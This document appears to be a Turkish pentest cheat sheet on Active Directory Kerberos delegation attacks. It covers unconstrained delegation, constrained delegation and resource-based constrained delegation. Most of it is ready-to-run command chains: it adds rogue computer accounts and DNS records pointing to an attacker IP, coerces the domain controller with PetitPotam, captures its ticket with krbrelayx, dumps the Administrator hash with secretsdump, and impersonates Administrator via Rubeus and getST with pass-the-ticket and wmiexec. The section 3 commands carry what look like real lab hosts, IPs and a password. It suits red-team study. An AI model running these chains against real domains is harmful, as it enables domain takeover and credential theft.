# Delegation

## 2. Unconstrained Delegation

### 2.2 Keşif (Enumeration)

```powershell
Import-Module .\PowerView.ps1

# PowerView
Get-DomainComputer -Unconstrained | Select-Object samaccountname, distinguishedname
Get-DomainUser -Unconstrained | Select-Object samaccountname, distinguishedname

# Yerleşik AD modülü
Get-ADComputer -Filter {TrustedForDelegation -eq $true} -Properties TrustedForDelegation, dNSHostName
Get-ADUser -Filter {TrustedForDelegation -eq $true} -Properties TrustedForDelegation

whoami /all
SeEnableDelegationPrivilege
```

### 2.4 Saldırı Zinciri (Attack Chain)

```bash
# [1] Bilgisayar hesabı ekle
impacket-addcomputer -dc-ip <DC_IP> -computer-name <COMP_NAME> <DOMAIN>/<USER>:'<PASS>'

# [2] Unconstrained Delegation etkinleştir
bloodyAD -u '<USER>' -d <DOMAIN> -p '<PASS>' --host <DC_IP> add uac '<COMP_NAME>$' -f TRUSTED_FOR_DELEGATION

# [3] DNS A kaydı ekle
python3 dnstool.py -u '<DOMAIN>\<USER>' -p '<PASS>' -r <COMP_NAME>.<DOMAIN> -d <DC_IP> --action add <ATTACKER_IP>

# [4] SPN ekle
python3 addspn.py -u '<DOMAIN>\<USER>' -p '<PASS>' -s 'cifs/<COMP_NAME>' -t '<COMP_NAME>$' -dc-ip <DC_IP> <DC_IP>

# [5] SPN doğrulama
bloodyAD -d <DOMAIN> --dc-ip <DC_IP> -u '<USER>' -p '<PASS>' get object '<COMP_NAME>$' --attr 'servicePrincipalName'

# [6] DNS doğrulama
dig <COMP_NAME>.<DOMAIN> @<DC_IP>

# [7] NT Hash hesapla
python3 -c "import hashlib,binascii; print(binascii.hexlify(hashlib.new('md4','<COMP_PASS>'.encode('utf-16-le')).digest()).decode())"

# [8] krbrelayx başlat (ayrı terminalde)
python3 krbrelayx.py -hashes :<NT_HASH> -aesKey <AES256>

# [9] PetitPotam tetikle (ayrı terminalde)
python3 PetitPotam.py -target-ip <DC_IP> -u '<COMP_NAME>$' -p '<COMP_PASS>' <COMP_NAME> dc1.<DOMAIN>

# [10] Ele geçirilen TGT ile sırları (secrets) çek
KRB5CCNAME=DC1\$@<DOMAIN_UPPER>_krbtgt@<DOMAIN_UPPER>.ccache \
impacket-secretsdump -just-dc-user Administrator -k dc1.<DOMAIN>
```

---

## 3. Protocol Transition ile Constrained Delegation (S4U2Self + S4U2Proxy)

```bash
python3 /home/sako/Tools/Impacket/examples/getTGT.py redelegate.vl/'FS01$':'sako2005!' -dc-ip 10.129.30.71
export KRB5CCNAME=FS01\$.ccache
klist

python3 /home/sako/Tools/bloodyAD/bloodyAD.py -d redelegate.vl -u helen.frost -p 'sako2005!' --host dc.redelegate.vl add uac 'FS01$' -f TRUSTED_TO_AUTH_FOR_DELEGATION

python3 /home/sako/Tools/bloodyAD/bloodyAD.py -d redelegate.vl -u helen.frost -p 'sako2005!' --host dc.redelegate.vl set object 'FS01$' msDS-AllowedToDelegateTo -v 'cifs/dc.redelegate.vl' -v 'ldap/dc.redelegate.vl'

python3 /home/sako/Tools/bloodyAD/bloodyAD.py -d redelegate.vl -u helen.frost -p 'sako2005!' --host dc.redelegate.vl get object 'FS01$' --attr msDS-AllowedToDelegateTo
python3 /home/sako/Tools/bloodyAD/bloodyAD.py -d redelegate.vl -u helen.frost -p 'sako2005!' --host dc.redelegate.vl get object RYAN.COOPER --attr userAccountControl

python3 /home/sako/Tools/Impacket/examples/getST.py -spn cifs/dc.redelegate.vl -impersonate ryan.cooper redelegate.vl/'FS01$':'sako2005!' -dc-ip 10.129.30.71

export KRB5CCNAME=ryan.cooper.ccache
python3 /home/sako/Tools/Impacket/examples/wmiexec.py -k -no-pass dc.redelegate.vl
```

---

## 4. Protocol Transition Olmadan Constrained Delegation (Yalnızca Kerberos)

### 4.2 Keşif (Enumeration)

```powershell
Import-Module .\PowerView.ps1

# PowerView - delegation hedefleri olan ancak Protocol Transition etkin OLMAYAN hesaplar
Get-DomainUser -AllowDelegation | Where-Object { $_.useraccountcontrol -notmatch "TRUSTED_TO_AUTH_FOR_DELEGATION" } | `
    Select-Object samaccountname, msds-allowedtodelegateto

# Yerleşik AD modülü
Get-ADUser -Filter {msDS-AllowedToDelegateTo -like "*" -and TrustedToAuthForDelegation -eq $false} `
    -Properties msDS-AllowedToDelegateTo, TrustedToAuthForDelegation, ServicePrincipalName
```

### 4.4 Kısıtlamayı Gözlemleme

```powershell
# NTLM hash elde etme
.\Rubeus.exe hash /password:sako2005! /user:constrained-svc /domain:warzone.oxsium.local

# S4U2Self bileti forwardable (iletilebilir) olmadığı için
# Administrator taklidi S4U2Proxy aşamasında başarısız olur
.\Rubeus.exe s4u /user:constrained-svc /rc4:BURAYA_RC4_HASH `
    /impersonateuser:Administrator `
    /msdsspn:CIFS/WIN-WARZONE.warzone.oxsium.local `
    /ptt
```

---

## 5. Resource-Based Constrained Delegation (RBCD)

### 5.2 Keşif (Enumeration)

```powershell
Import-Module .\PowerView.ps1

# PowerView - RBCD zaten yapılandırılmış nesneleri bul
Get-DomainComputer -Properties name, msds-allowedtoactonbehalfofotheridentity | `
    Where-Object { $_.'msds-allowedtoactonbehalfofotheridentity' }

# Yerleşik AD modülü
Get-ADComputer -Filter * -Properties msDS-AllowedToActOnBehalfOfOtherIdentity | `
    Where-Object { $_.'msDS-AllowedToActOnBehalfOfOtherIdentity' }

# Mevcut kullanıcının MachineAccountQuota değerini kontrol et (kaç bilgisayar nesnesi oluşturabileceği)
Get-ADObject (Get-ADDomain).DistinguishedName -Properties ms-DS-MachineAccountQuota

# Kontrol edilen bir hesabın GenericAll/GenericWrite yetkisine sahip olduğu nesneleri bul (BloodHound bunu daha kapsamlı gösterir)
Get-DomainObjectAcl -Identity "RBCD-PC" -ResolveGUIDs | `
    Where-Object { $_.ActiveDirectoryRights -match "GenericAll|GenericWrite|WriteProperty" }
```

### 5.4 Saldırı Zinciri — Saldırgan Kontrollü Nesne

```powershell
Import-Module .\PowerView.ps1

# 1. Saldırgan kontrollü bilgisayar hesabı oluştur (gerçek senaryoyu simüle etmek için düşük yetkili kullanıcı ile çalıştır)
$ComputerName = "EVIL-PC"
$Password = ConvertTo-SecureString "Ev1lP@ss123!" -AsPlainText -Force

New-ADComputer -Name $ComputerName -SAMAccountName "$ComputerName`$" `
    -AccountPassword $Password -Enabled $true `
    -Path "OU=Delegation,DC=warzone,DC=oxsium,DC=local"

# 2. EVIL-PC$ hesabının SID değerini çözümle
$evilSID = Convert-NameToSid EVIL-PC$

# 3. RBCD-PC'nin msDS-AllowedToActOnBehalfOfOtherIdentity özniteliğini EVIL-PC$ olarak ayarla
Set-ADComputer -Identity "RBCD-PC" -PrincipalsAllowedToDelegateToAccount "EVIL-PC$"

# 4. Doğrula
$rbcd = Get-ADComputer -Identity "RBCD-PC" -Properties msDS-AllowedToActOnBehalfOfOtherIdentity
$rbcd.'msDS-AllowedToActOnBehalfOfOtherIdentity'.Access

# 5. EVIL-PC$ parolasını NTLM hash'e dönüştür
.\Rubeus.exe hash /password:Ev1lP@ss123! /user:EVIL-PC$ /domain:warzone.oxsium.local

# 6. Tam S4U zinciri: RBCD-PC'nin CIFS servisine karşı Administrator taklidi yap
.\Rubeus.exe s4u /user:EVIL-PC$ /rc4:BURAYA_RC4_HASH `
    /impersonateuser:Administrator `
    /msdsspn:CIFS/RBCD-PC.warzone.oxsium.local `
    /domain:warzone.oxsium.local `
    /ptt

# 7. Erişimi doğrula
klist
ls \\RBCD-PC.warzone.oxsium.local\C$
```
